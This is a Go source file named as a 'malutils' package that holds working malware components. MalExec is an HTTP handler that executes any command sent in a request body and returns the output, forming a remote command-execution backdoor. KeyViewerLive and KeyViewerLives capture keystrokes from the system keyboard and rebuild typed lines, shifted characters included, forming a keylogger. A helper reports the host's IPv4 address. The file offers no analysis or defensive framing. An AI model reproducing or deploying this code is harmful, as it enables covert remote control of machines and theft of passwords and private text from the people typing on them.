package malutils

import (
	"net/http"
    "os/exec"
    "strings"
    "io"
	"errors"
	"fmt"
	"net"
	"github.com/MarinX/keylogger"
	"log"
	"bytes"
	"time"
	"github.com/ttacon/chalk"

)



var blueOnwhite =chalk.Blue.NewStyle().WithBackground(chalk.White)



func MalExec(w http.ResponseWriter, req *http.Request){
    bodyBytes,err:=io.ReadAll(req.Body)
    if err != nil {
		http.Error(w, "Failed to read body", http.StatusBadRequest)
		return
	}
    bodyStr := strings.TrimSpace(string(bodyBytes))
    fmt.Println("Received body:", bodyStr)

    cmdd:=exec.Command(bodyStr)
    comads,err:=cmdd.Output()
    if err != nil {
        panic(err)
    }
    // fmt.Print(string(comads))
    defer req.Body.Close()
    
    fmt.Fprintf(w,"%s", string(comads))
    
}





// GetPrimaryIPv4 returns the first non-loopback IPv4 address found (string).
// Returns an error if none found.
func GetPrimaryIPv4() (string, error) {
	ifaces, err := net.Interfaces()
	if err != nil {
		return "", err
	}

	for _, iface := range ifaces {
		// skip down or loopback interfaces
		if iface.Flags&net.FlagUp == 0 {
			continue
		}
		if iface.Flags&net.FlagLoopback != 0 {
			continue
		}

		addrs, err := iface.Addrs()
		if err != nil {
			continue
		}
		for _, addr := range addrs {
			var ip net.IP
			switch v := addr.(type) {
			case *net.IPNet:
				ip = v.IP
			case *net.IPAddr:
				ip = v.IP
			}
			if ip == nil {
				continue
			}
			ip4 := ip.To4()
			if ip4 == nil {
				continue // not IPv4
			}
			// found a non-loopback IPv4
			return ip4.String(), nil
		}
	}

	return "", errors.New("no non-loopback IPv4 address found")
}



func KeyViewerLive() {
	
	keyboard := keylogger.FindAllKeyboardDevices()
	if len(keyboard)<=0{
		log.Fatal("no keyboard is found are you running as root?")
	}

    fmt.Println("Keyboard found:", keyboard)

    // Open keyboard for reading
    k, err := keylogger.New(keyboard[0])
    if err != nil {
        log.Fatal(err)
    }
    defer k.Close()

    fmt.Println("Listening for key events...")
    for e := range k.Read() {
        if e.Type == keylogger.EvKey && e.KeyPress() {
			
            fmt.Println("Pressed key:", e.KeyString())
        }
    }

	
}




var keyMap = map[string]string{
	"A": "a", "B": "b", "C": "c", "D": "d", "E": "e",
	"F": "f", "G": "g", "H": "h", "I": "i", "J": "j",
	"K": "k", "L": "l", "M": "m", "N": "n", "O": "o",
	"P": "p", "Q": "q", "R": "r", "S": "s", "T": "t",
	"U": "u", "V": "v", "W": "w", "X": "x", "Y": "y",
	"Z": "z",
	"1": "1", "2": "2", "3": "3", "4": "4", "5": "5",
	"6": "6", "7": "7", "8": "8", "9": "9", "0": "0",
	"SPACE": " ",
	"MINUS": "-", "EQUAL": "=", "LEFTBRACE": "[", "RIGHTBRACE": "]",
	"BACKSLASH": "\\", "SEMICOLON": ";", "APOSTROPHE": "'",
	"GRAVE": "`", "COMMA": ",", "DOT": ".", "SLASH": "/",
	// Support KEY_ prefix for compatibility
	"KEY_A": "a", "KEY_B": "b", "KEY_C": "c", "KEY_D": "d", "KEY_E": "e",
	"KEY_F": "f", "KEY_G": "g", "KEY_H": "h", "KEY_I": "i", "KEY_J": "j",
	"KEY_K": "k", "KEY_L": "l", "KEY_M": "m", "KEY_N": "n", "KEY_O": "o",
	"KEY_P": "p", "KEY_Q": "q", "KEY_R": "r", "KEY_S": "s", "KEY_T": "t",
	"KEY_U": "u", "KEY_V": "v", "KEY_W": "w", "KEY_X": "x", "KEY_Y": "y",
	"KEY_Z": "z",
	"KEY_1": "1", "KEY_2": "2", "KEY_3": "3", "KEY_4": "4", "KEY_5": "5",
	"KEY_6": "6", "KEY_7": "7", "KEY_8": "8", "KEY_9": "9", "KEY_0": "0",
	"KEY_SPACE": " ",
	"KEY_MINUS": "-", "KEY_EQUAL": "=", "KEY_LEFTBRACE": "[", "KEY_RIGHTBRACE": "]",
	"KEY_BACKSLASH": "\\", "KEY_SEMICOLON": ";", "KEY_APOSTROPHE": "'",
	"KEY_GRAVE": "`", "KEY_COMMA": ",", "KEY_DOT": ".", "KEY_SLASH": "/",
}

// shiftKeyMap maps key names to shifted characters (uppercase or symbols)
var shiftKeyMap = map[string]string{
	"A": "A", "B": "B", "C": "C", "D": "D", "E": "E",
	"F": "F", "G": "G", "H": "H", "I": "I", "J": "J",
	"K": "K", "L": "L", "M": "M", "N": "N", "O": "O",
	"P": "P", "Q": "Q", "R": "R", "S": "S", "T": "T",
	"U": "U", "V": "V", "W": "W", "X": "X", "Y": "Y",
	"Z": "Z",
	"1": "!", "2": "@", "3": "#", "4": "$", "5": "%",
	"6": "^", "7": "&", "8": "*", "9": "(", "0": ")",
	"MINUS": "_", "EQUAL": "+", "LEFTBRACE": "{", "RIGHTBRACE": "}",
	"BACKSLASH": "|", "SEMICOLON": ":", "APOSTROPHE": "\"",
	"GRAVE": "~", "COMMA": "<", "DOT": ">", "SLASH": "?",
	// Support KEY_ prefix for compatibility
	"KEY_A": "A", "KEY_B": "B", "KEY_C": "C", "KEY_D": "D", "KEY_E": "E",
	"KEY_F": "F", "KEY_G": "G", "KEY_H": "H", "KEY_I": "I", "KEY_J": "J",
	"KEY_K": "K", "KEY_L": "L", "KEY_M": "M", "KEY_N": "N", "KEY_O": "O",
	"KEY_P": "P", "KEY_Q": "Q", "KEY_R": "R", "KEY_S": "S", "KEY_T": "T",
	"KEY_U": "U", "KEY_V": "V", "KEY_W": "W", "KEY_X": "X", "KEY_Y": "Y",
	"KEY_Z": "Z",
	"KEY_1": "!", "KEY_2": "@", "KEY_3": "#", "KEY_4": "$", "KEY_5": "%",
	"KEY_6": "^", "KEY_7": "&", "KEY_8": "*", "KEY_9": "(", "KEY_0": ")",
	"KEY_MINUS": "_", "KEY_EQUAL": "+", "KEY_LEFTBRACE": "{", "KEY_RIGHTBRACE": "}",
	"KEY_BACKSLASH": "|", "KEY_SEMICOLON": ":", "KEY_APOSTROPHE": "\"",
	"KEY_GRAVE": "~", "KEY_COMMA": "<", "KEY_DOT": ">", "KEY_SLASH": "?",
}

func KeyViewerLives() {
	// Find all keyboard devices
	keyboards := keylogger.FindAllKeyboardDevices()
	if len(keyboards) == 0 {
		log.Fatal("No keyboard found. Are you running as root?")
	}
	fmt.Println("Available keyboards:", keyboards)
	fmt.Println("Using keyboard:", keyboards[0])

	// Open the first keyboard device
	k, err := keylogger.New(keyboards[0])
	if err != nil {
		log.Fatal("Failed to open keyboard:", err)
	}
	defer k.Close()

	// Buffer to store typed characters
	var lineBuffer bytes.Buffer
	const inactivityTimeout = 3 * time.Second
	timer := time.NewTimer(inactivityTimeout)
	shiftPressed := false // Track Shift key state
	lastKeyCode := -1    // Track last key code to avoid key-repeat duplicates

	fmt.Println("Listening for key events... (output on ENTER or after 3s inactivity)")

	for {
		select {
		// --- CASE 1: A key event is received ---
		case e := <-k.Read():
			// Only process key-press events (ignore key-release or other events)
			if e.Type != keylogger.EvKey || !e.KeyPress() {
				continue
			}

			// Get the key name (e.g., "E", "SPACE")
			keyName := e.KeyString()
			fmt.Printf("Raw key event: Code=%d, KeyName=%s\n", e.Code, keyName)

			// Skip duplicate key-repeat events
			if int(e.Code) == lastKeyCode {
				// fmt.Println("Ignored duplicate key-repeat:", keyName)
				continue
			}
			lastKeyCode = int(e.Code)

			// Handle Shift key
			if keyName == "LEFTSHIFT" || keyName == "RIGHTSHIFT" || keyName == "KEY_LEFTSHIFT" || keyName == "KEY_RIGHTSHIFT" {
				shiftPressed = true
				// fmt.Println("Shift pressed:", shiftPressed)
				continue
			}

			resetTimer := false
			// Handle special keys
			switch keyName {
			case "ENTER", "KEY_ENTER":
				if lineBuffer.Len() > 0 {
					fmt.Println("Output (Enter):", lineBuffer.String())
					lineBuffer.Reset()
				} else {
					fmt.Println("Enter pressed, buffer empty")
				}
				resetTimer = true

			case "SPACE", "KEY_SPACE":
				lineBuffer.WriteString(" ")
				fmt.Println("Space pressed: Current buffer:", lineBuffer.String())
				resetTimer = true

			case "BACKSPACE", "KEY_BACKSPACE":
				if lineBuffer.Len() > 0 {
					bs := lineBuffer.Bytes()
					lineBuffer.Truncate(lineBuffer.Len() - 1)
					fmt.Println("Backspace: Current buffer:", lineBuffer.String(), "| Removed:", string(bs[len(bs)-1]))
				} else {
					fmt.Println("Backspace pressed, buffer empty")
				}
				resetTimer = true

			default:
				// Handle printable characters
				var char string
				if shiftPressed {
					char = shiftKeyMap[keyName]
				} else {
					char = keyMap[keyName]
				}

				if char != "" {
					lineBuffer.WriteString(char)
					fmt.Println("Key pressed:", char, "| Current buffer:", lineBuffer.String())
					resetTimer = true
				} else {
					fmt.Println("Ignored unmapped key:", keyName)
				}
			}

			// Reset Shift state after processing a non-Shift key
			if keyName != "LEFTSHIFT" && keyName != "RIGHTSHIFT" && keyName != "KEY_LEFTSHIFT" && keyName != "KEY_RIGHTSHIFT" {
				shiftPressed = false
				fmt.Println("Shift reset:", shiftPressed)
			}

			// Reset the inactivity timer if a valid key was processed
			if resetTimer {
				if !timer.Stop() {
					select {
					case <-timer.C: // Drain the timer channel
					default:
					}
				}
				timer.Reset(inactivityTimeout)
			}

		// --- CASE 2: Inactivity timer fires ---
		case <-timer.C:
			if lineBuffer.Len() > 0 {
				fmt.Println("\n keys contents",blueOnwhite.WithTextStyle(chalk.Bold).Style(lineBuffer.String()) )
				lineBuffer.Reset()
			} else {
				fmt.Println("Inactivity timeout: Buffer empty")
			}
			timer.Reset(inactivityTimeout)
		}
	}
}













